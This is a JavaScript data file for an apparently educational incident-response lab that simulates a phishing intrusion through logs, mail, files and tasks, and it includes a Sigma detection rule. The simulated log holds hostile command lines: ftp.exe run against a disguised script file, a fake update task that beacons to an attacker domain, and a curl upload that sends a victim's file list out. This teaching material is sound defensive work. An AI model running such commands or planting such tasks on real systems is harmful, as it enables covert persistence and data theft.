// The computer and the log of the case. Everything here is invented, made from what the reports describe.
// LAB.log: h computer, t time, k kind (proc, dns, file), a attack line; for a process: p program, c command, f its father, o original name
(root=>{
const S='C:\\Windows\\System32\\',N='NADIA-PC',O='OMAR-PC',F='FILES-01',B='C:\\Windows\\explorer.exe',V=S+'svchost.exe',U='C:\\Users\\nadia\\',DN=U+'Downloads\\NV-683\\';
const P=(h,t,p,c,f,a,x)=>({h,t,k:'proc',p,c,f,a,...x}),D=(h,t,q,p,a,x)=>({h,t,k:'dns',q,p,a,...x}),W=(h,t,w,q,p,a,x)=>({h,t,k:'file',w,q,p,a,...x});
const log=[
 P(F,'02:00:00',S+'cmd.exe','cmd.exe /c C:\\Jobs\\nightly.bat',V,0,{y:'The night job of the file server. It has run every night for years.'}),
 P(F,'02:00:02',S+'ftp.exe','ftp.exe -s:C:\\Jobs\\send_report.txt',S+'cmd.exe',0,{y:'The same old program, for its real work: it sends a report to another office.'}),
 P(F,'02:04:10',S+'curl.exe','curl.exe -o C:\\Jobs\\rates.csv https://rates.example/today.csv',S+'cmd.exe',0),
 P(N,'08:51:12','C:\\Program Files\\Mail\\mail.exe','mail.exe',B,0,{y:'She opens her mail at the start of the day.'}),
 P(N,'08:52:40','C:\\Program Files\\Browser\\browser.exe','browser.exe',B,0,{y:'She opens the browser.'}),
 D(N,'08:52:44','news.example','browser.exe',0,{y:'She reads the news. Nothing strange.'}),
 P(N,'09:03:18','C:\\Program Files\\Sheets\\sheets.exe','sheets.exe "'+U+'Documents\\Budget 2027.xlsx"',B,0,{y:'She works on the budget.'}),
 P(O,'09:40:07',S+'msiexec.exe','msiexec.exe /i "C:\\Installers\\PdfReader.msi" /passive',S+'cmd.exe',0),
 P(O,'10:03:15',S+'cmd.exe','cmd.exe /c start "" guests.xlsx & msiexec.exe /i Visa_Details.msi /qn',B,1),
 P(O,'10:03:16',S+'msiexec.exe','msiexec.exe /i Visa_Details.msi /qn',S+'cmd.exe',1),
 P(O,'10:03:24','C:\\Users\\omar\\AppData\\Local\\bruzsvc.exe','bruzsvc.exe',S+'msiexec.exe',1),
 D(O,'10:03:31','rivingtonclarks[.]com','bruzsvc.exe',1),
 P(N,'10:15:00',S+'usoclient.exe','usoclient.exe StartScan',V,0,{y:'This one is the real Windows Update. Its father is svchost, and it is where it should be.'}),
 D(N,'11:20:09','printer.office.example','spoolsv.exe',0,{y:'The printer.'}),
 P(O,'11:45:30',S+'cmd.exe','cmd.exe',B,0),
 W(N,'14:11:32','new',U+'Downloads\\NV-683 Request for Bilateral Meeting.zip','mail.exe',1,{y:'She saves the attachment. This is the way in, but the message itself tells you more. Look for it in the mail.'}),
 W(N,'14:12:05','new',DN+'res.ico','explorer.exe',1,{y:'The file comes out of the zip. Go and open it: it is in the Files window.'}),
 P(N,'14:12:41',S+'ftp.exe','ftp.exe -s:res.ico',B,1,{o:'ftp.exe',y:'This is it: a program from the nineties starts, and reads an "icon". You will find both ends of this in the Files window.'}),
 P(N,'14:12:41',S+'cmd.exe','cmd.exe /c more res.ico',S+'ftp.exe',1,{y:'The father is ftp.exe. A program for moving files has opened a command line. Where did it read that order?'}),
 P(N,'14:12:43',S+'schtasks.exe','schtasks.exe /create /tn "Microsoft Update Check" ...',S+'cmd.exe',1,{y:'Somebody creates a task. Look at it in the Tasks window: there you can see what it does.'}),
 P(N,'14:12:44',S+'curl.exe','curl.exe -o err.log https://techtalkhelp[.]com/...',S+'cmd.exe',1,{y:'It asks for orders, and saves them in a file with a boring name. Something comes in here. The question is what goes out.'}),
 D(N,'14:12:44','techtalkhelp[.]com','curl.exe',1,{y:'The address of the attackers. It is a good clue, but it only says who it talked to, and not what left.'}),
 P(N,'14:12:58',S+'tasklist.exe','tasklist.exe',S+'cmd.exe',1,{y:'It looks at which programs are running, to find out which antivirus you have.'}),
 W(N,'14:13:02','new',U+'AppData\\Local\\Temp\\abc.pdf','cmd.exe',1,{y:'A PDF written by a command line. Inside is the list of her folders. A moment later it is gone: look at the next lines.'}),
 P(N,'14:13:09',S+'curl.exe','curl.exe -F file=@abc.pdf https://techtalkhelp[.]com/...',S+'cmd.exe',1,{key:'out'}),
 W(N,'14:13:12','gone',U+'AppData\\Local\\Temp\\abc.pdf','cmd.exe',1,{y:'It deletes the file, so that you do not find it. The line just before says where it went.'}),
 P(N,'14:20:33','C:\\Program Files\\Browser\\browser.exe','browser.exe https://menu.office.example',B,0,{y:'She looks at the menu of the canteen. She has already forgotten the invitation.'}),
 P(N,'14:42:43',S+'cmd.exe','cmd.exe /c curl.exe -o err.log https://techtalkhelp[.]com/...',V,1,{y:'Half an hour later it runs again, and nobody has touched anything. What is waking it up?'}),
];
// what the attacker can change. Each one rewrites the log
const swap=(l,f)=>l.map(e=>e.a?f({...e}):e),all=(e,a,b)=>{for(const k of['p','c','f','q'])if(e[k])e[k]=e[k].split(a).join(b);return e};
const moves=[
 {id:'end',n:'Another file ending',d:'res.ico is now called res.dat',f:l=>swap(l,e=>all(e,'res.ico','res.dat'))},
 {id:'copy',n:'A copy of ftp.exe',d:'It runs from a copy called help.exe',f:l=>swap(l,e=>{for(const k of['p','f'])if(e[k]===S+'ftp.exe')e[k]='C:\\Users\\Public\\help.exe';if(e.c)e.c=e.c.replace(/^ftp\.exe/,'help.exe');return e})},
 {id:'name',n:'New names',d:'The installer and the spy have other names',f:l=>swap(l,e=>all(all(e,'Visa_Details.msi','Travel_Form.msi'),'bruzsvc.exe','prnhost.exe'))},
 {id:'site',n:'New addresses',d:'They buy other domains',f:l=>swap(l,e=>all(all(e,'techtalkhelp[.]com','new-address.example'),'rivingtonclarks[.]com','other-address.example'))},
];
// the fields that Sigma expects
const event=e=>{const o=x=>x&&x.split('\\').pop(),r=x=>x&&x.split('[.]').join('.');return e.k==='proc'?{cat:'process_creation',src:e,d:{Image:e.p,OriginalFileName:e.o||o(e.p),CommandLine:r(e.c),ParentImage:e.f}}:e.k==='dns'?{cat:'dns_query',src:e,d:{QueryName:r(e.q),Image:e.p}}:{cat:'file_event',src:e,d:{TargetFilename:e.q,Image:e.p}}};
root.LAB={log,moves,event,me:N,
 rules:[
  {f:'sigma/01',n:'The behaviour',cat:'process_creation',for:[N],d:'An old program does something that is not its job.'},
  {f:'sigma/02',n:'The names',cat:'process_creation',for:[O],d:'The names that this group gives to its files.'},
  {f:'sigma/03',n:'The addresses',cat:'dns_query',for:[N,O],d:'The domains that the reports published.'}],
 people:{[N]:'Nadia\u2019s computer',[O]:'Omar\u2019s computer',[F]:'The file server'},
 dare:{moves:['end','copy'],rule:0,answer:`selection:
  OriginalFileName: 'ftp.exe'
  CommandLine|contains: '-s:'
filter_night_job:
  CommandLine|contains: '\\Jobs\\'
condition: selection and not filter_night_job
`},
 ask:[
  {id:'in',q:'How did it get in?',hint:'She talked about an invitation. Start with her mail.',app:'mail'},
  {id:'click',q:'What did she really open?',hint:'In Files, open Downloads and then NV-683. Turn on "Show everything" and look at the document again.',app:'files'},
  {id:'orders',q:'Where were the orders hidden?',hint:'In the same folder there is a hidden picture. Try to open it. Then open it as text.',app:'files'},
  {id:'back',q:'How does it come back?',hint:'At 14:42 it ran again by itself. Look in Tasks at what each one runs, and not at its name.',app:'tasks'},
  {id:'out',q:'What left this computer?',hint:'In the Log, write curl in the search box. One of the lines sends a file.',app:'log'}],
 mail:[
  {f:'IT help',s:'The new printer is ready',t:'Mon 16:20',b:['The printer on the second floor works again.','You do not have to install anything.'],y:'It asks for nothing, it has no link and no file. It is only a notice.'},
  {f:'Canteen',s:'Menu of the week',t:'Mon 17:02',b:['Tuesday: lentils or fish.','Wednesday: rice.'],at:'menu.pdf',y:'It has a file, but it is a real PDF, and it arrives every Monday from the same address.'},
  {f:'Protocol Office',ad:'protocol.office@mail.example',s:'NV-683 Request for Bilateral Meeting',t:'Tue 14:05',b:['Dear Madam,','Please find attached the request for a bilateral meeting. We need your answer today.','With our highest consideration,'],at:'NV-683 Request for Bilateral Meeting.zip',key:'in'},
  {f:'Omar',s:'Lunch?',t:'Tue 12:40',b:['I am going down at one. Are you coming?'],y:'Omar only wants to have lunch.'},
  {f:'Travel desk',s:'Your ticket for the 24th',t:'Tue 09:15',b:['Your train is booked. The ticket is in the travel application.'],y:'She asked for that ticket, and the message does not send her anywhere.'}],
 files:{
  Desktop:[{n:'Holiday.jpg',i:'img',v:'A photo of a beach. It opens as a photo.',y:'It is a real photo.'},{n:'Phone numbers.txt',i:'doc',v:'Reception 100\nIT help 111\nOmar 214',y:'A list of phone numbers.'}],
  Documents:[{n:'Budget 2027.xlsx',i:'doc',v:'A sheet with numbers. She was working on it this morning.',y:'Her own work, from this morning.'},{n:'Minutes of October.docx',i:'doc',v:'Notes from a meeting.',y:'Notes from a meeting, saved in October.'}],
  Downloads:[{n:'NV-683',i:'dir',to:'NV-683'},{n:'NV-683 Request for Bilateral Meeting.zip',i:'zip',v:'The attachment of the message. She has already opened it: the content is in the folder NV-683.',y:'It is what the message brought. Go inside the folder NV-683 to see what she opened.'},{n:'menu.pdf',i:'doc',v:'Tuesday: lentils or fish.',y:'A real PDF with the menu.'}],
  'NV-683':[
   {n:'Request for Bilateral Meeting.pdf',real:'Request for Bilateral Meeting.pdf.lnk',i:'doc',i2:'link',v:'It has the picture of a document. When she opened it, she only saw: \u201cExplorer was unable to open this file!\u201d',v2:'It is not a document. It is a shortcut, and this is what it opens:',code:'ftp.exe -s:res.ico',key:'click',need:'You are right to suspect this file, but how do you know? Turn on "Show everything" and look at it again.'},
   {n:'res.ico',hide:1,i:'img',v:'The picture cannot be shown. This file is not a picture.',text:'!more res.ico\n!  ... create the task "Microsoft Update Check"\n!  ... ask for orders at techtalkhelp[.]com\n!  ... show the message "Explorer was unable to open this file!"',key:'orders',need:'A picture that does not open is strange, but it is not proof. Open it as text.'}]},
 tasks:[
  {n:'Browser update',w:'Every day at 11:00',r:'C:\\Program Files\\Browser\\update.exe',y:'It runs the updater of the browser, from the folder of the browser.'},
  {n:'Disk check',w:'Sundays at 03:00',r:S+'defrag.exe C:',y:'A Windows task, and it runs a Windows tool for disks.'},
  {n:'Microsoft Update Check',w:'Every 30 minutes',r:'cmd.exe /c curl.exe -o err.log https://techtalkhelp[.]com/...',key:'back'},
  {n:'Sync the clock',w:'Every day at 05:00',r:S+'w32tm.exe /resync',y:'It sets the clock. It does not talk to anybody strange.'},
  {n:'Antivirus scan',w:'Every day at 13:00',r:'C:\\Program Files\\Guard\\scan.exe /quick',y:'The daily scan. Today it found nothing, by the way.'}],
 done:{in:'The message. It is urgent, it comes from outside, and it brings a zip.',click:'The document was a shortcut, and it opened ftp.exe.',orders:'res.ico is a list of orders. Each line that begins with ! is run by Windows.',back:'A false update task, every thirty minutes.',out:'abc.pdf, with the list of her folders. Three seconds later they deleted it.'}
};
if(typeof module==='object')module.exports=root.LAB;
})(typeof window==='object'?window:globalThis);
